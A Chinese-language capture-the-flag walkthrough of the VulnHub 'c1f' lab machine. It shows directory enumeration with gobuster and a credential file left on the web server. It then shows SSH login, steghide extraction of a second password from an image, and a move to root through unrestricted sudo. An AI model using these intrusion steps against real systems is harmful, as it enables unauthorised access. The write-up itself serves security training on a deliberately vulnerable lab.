---
date: 2023-08-05T19:30:35+08:00
title : 'VulnHub-c1f'
categories:
  - Target Machine
tags:
  - vulnhub
---

```text
$ gobuster dir -u http://192.168.56.117 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x html,txt,php,zip
/.html                (Status: 403) [Size: 279]
/index.html           (Status: 200) [Size: 10918]
/notes.txt            (Status: 200) [Size: 86]
```

wget尝试在web服务器中下载

下载成功！

```text
$ cat imformations/notes.txt
1- i should finish my second lab
2- i should delete the remb.txt file and remb2.txt
```

wget尝试在web服务器中下载

下载成功！

```text
$ cat creds/remb.txt
first_stage:flagitifyoucan1234
```

获得一组凭据

尝试ssh登录

```text
$ ssh first_stage@192.168.56.117
first_stage@192.168.56.117's password: flagitifyoucan1234
Welcome to Ubuntu 18.04.4 LTS (GNU/Linux 4.15.0-96-generic x86_64)

 * Documentation:  https://help.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/advantage

  System information as of Sat Aug  5 11:53:52 UTC 2023

  System load:  0.06              Processes:             93
  Usage of /:   38.6% of 9.78GB   Users logged in:       1
  Memory usage: 38%               IP address for enp0s3: 192.168.56.117
  Swap usage:   0%


23 packages can be updated.
0 updates are security updates.

Failed to connect to https://changelogs.ubuntu.com/meta-release-lts. Check your Internet connection or proxy settings


Last login: Sat Aug  5 11:49:40 2023 from 192.168.56.116
$ bash
first_stage@mhz_c1f:~$
```

登录成功！

```text
first_stage@mhz_c1f:~$ cat user.txt
HEEEEEY , you did it
that's amazing , good job man

so just keep it up and get the root bcz i hate low privileges ;)

#mhz_cyber

$ scp first_stage@192.168.56.117:/home/mhz_c1f/Paintings/* ./
first_stage@192.168.56.117's password: flagitifyoucan1234
19th century American.jpeg                                            100%  437KB  21.0MB/s   00:00
Frank McCarthy.jpeg                                                   100%  348KB  26.2MB/s   00:00
Russian beauty.jpeg                                                   100%  507KB  27.3MB/s   00:00
spinning the wool.jpeg                                                100%  905KB  30.9MB/s   00:00
```

打开图片，发现是油画，没有明显的图片上隐写

```text
$ file *.jpeg
19th century American.jpeg: JPEG image data, JFIF standard 1.01, aspect ratio, density 1x1, segment length 16, Exif Standard: [TIFF image data, little-endian, direntries=3, software=Google], baseline, precision 8, 1600x994, components 3
Frank McCarthy.jpeg:        JPEG image data, JFIF standard 1.01, resolution (DPI), density 300x300, segment length 16, Exif Standard: [TIFF image data, big-endian, direntries=4], baseline, precision 8, 1500x2049, components 3
Russian beauty.jpeg:        JPEG image data, JFIF standard 1.02, resolution (DPCM), density 0x0, segment length 16, comment: "ACD Systems Digital Imaging", baseline, precision 8, 810x1280, components 3
spinning the wool.jpeg:     JPEG image data, JFIF standard 1.01, aspect ratio, density 1x1, segment length 16, baseline, precision 8, 2000x2000, components 3

$ binwalk *.jpeg
Scan Time:     2023-08-05 08:08:34
Target File:   /home/kali/Vuln_Targets/c1f/documents/19th century American.jpeg
MD5 Checksum:  5cafa72a6fe50328afaba3de8a8d2926
Signatures:    411

DECIMAL       HEXADECIMAL     DESCRIPTION
--------------------------------------------------------------------------------
0             0x0             JPEG image data, JFIF standard 1.01
30            0x1E            TIFF image data, little-endian offset of first image directory: 8


Scan Time:     2023-08-05 08:08:34
Target File:   /home/kali/Vuln_Targets/c1f/documents/Frank McCarthy.jpeg
MD5 Checksum:  764d621ded4a62d04137349d0947610d
Signatures:    411

DECIMAL       HEXADECIMAL     DESCRIPTION
--------------------------------------------------------------------------------
0             0x0             JPEG image data, JFIF standard 1.01
30            0x1E            TIFF image data, big-endian, offset of first image directory: 8
4704          0x1260          Copyright string: "Copyright (c) 1998 Hewlett-Packard Company"


Scan Time:     2023-08-05 08:08:35
Target File:   /home/kali/Vuln_Targets/c1f/documents/Russian beauty.jpeg
MD5 Checksum:  fded779eef067f984aea9ecb68a3deac
Signatures:    411

DECIMAL       HEXADECIMAL     DESCRIPTION
--------------------------------------------------------------------------------
0             0x0             JPEG image data, JFIF standard 1.02


Scan Time:     2023-08-05 08:08:35
Target File:   /home/kali/Vuln_Targets/c1f/documents/spinning the wool.jpeg
MD5 Checksum:  44d2017fcafaa9ed3c30a0224473eda7
Signatures:    411

DECIMAL       HEXADECIMAL     DESCRIPTION
--------------------------------------------------------------------------------
0             0x0             JPEG image data, JFIF standard 1.01
```

steghide 尝试读取数据，我们没有密码，尝试空密码，尝试后发现确实是空密码

```text
$ steghide info spinning\ the\ wool.jpeg
"spinning the wool.jpeg":
  format: jpeg
  capacity: 60.0 KB
Try to get information about embedded data ? (y/n) y
Enter passphrase:
  embedded file "remb2.txt":
    size: 85.0 Byte
    encrypted: rijndael-128, cbc
    compressed: yes
```

发现有信息

```text
$ steghide extract -sf spinning\ the\ wool.jpeg
Enter passphrase:
wrote extracted data to "remb2.txt".
```

成功提取！

```text
$ cat creds/remb2.txt
ooh , i know should delete this , but i cant' remember it
screw me

mhz_c1f:1@ec1f

first_stage@mhz_c1f:/home/mhz_c1f/Paintings$ su mhz_c1f
Password: 1@ec1f
mhz_c1f@mhz_c1f:~/Paintings$ id
uid=1000(mhz_c1f) gid=1000(mhz_c1f) groups=1000(mhz_c1f),4(adm),24(cdrom),27(sudo),30(dip),46(plugdev),108(lxd)
```

成功切换用户！

```text
mhz_c1f@mhz_c1f:~/Paintings$ sudo -l
[sudo] password for mhz_c1f:
Matching Defaults entries for mhz_c1f on mhz_c1f:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User mhz_c1f may run the following commands on mhz_c1f:
    (ALL : ALL) ALL
```

无需提权，sudo权限是all

```text
mhz_c1f@mhz_c1f:~/Paintings$ sudo su
root@mhz_c1f:/home/mhz_c1f/Paintings# id
uid=0(root) gid=0(root) groups=0(root)

root@mhz_c1f:~# cat .root.txt
OwO HACKER MAN :D

Well done sir , you have successfully got the root flag.
I hope you enjoyed in this mission.

#mhz_cyber
```
